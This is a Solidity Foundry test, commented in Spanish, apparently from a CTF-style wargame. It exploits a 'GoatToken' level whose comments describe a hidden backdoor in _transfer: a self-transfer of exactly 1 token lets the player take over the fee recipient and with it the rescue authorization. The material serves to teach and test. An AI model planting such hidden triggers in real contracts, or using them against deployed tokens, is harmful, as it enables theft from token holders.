// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/levels/GoatToken.sol";

contract GoatTokenTest is Test {
    GoatToken level;
    address player = address(0xBEEF);

    function setUp() public {
        // El Spawner despliega el token: owner = este contrato de test.
        level = new GoatToken();
        // Preparación del Spawner: el owner funda al jugador con unos tokens.
        // Al venir del owner, esta transferencia va sin impuestos ni límites.
        level.transfer(player, 5 * 10**9);
    }

    function test_Exploit() public {
        // El jugador empieza SIN ser el destinatario de fees ni el owner.
        assertTrue(level.ethRecipient() != player, "ya era el recipient");
        assertTrue(level.owner() != player, "el jugador no debe ser owner");

        vm.startPrank(player, player);
        // Backdoor oculto en _transfer: una autotransferencia de exactamente
        // 1 GOAT (10**decimals) reasigna _ethRecipient al que la hace.
        level.transfer(player, 1 * 10**9);
        vm.stopPrank();

        // Secuestrado el destinatario de fees: ahora pasa onlyRescueAuthorized.
        assertEq(level.ethRecipient(), player, "no secuestramos el fee recipient");
    }
}
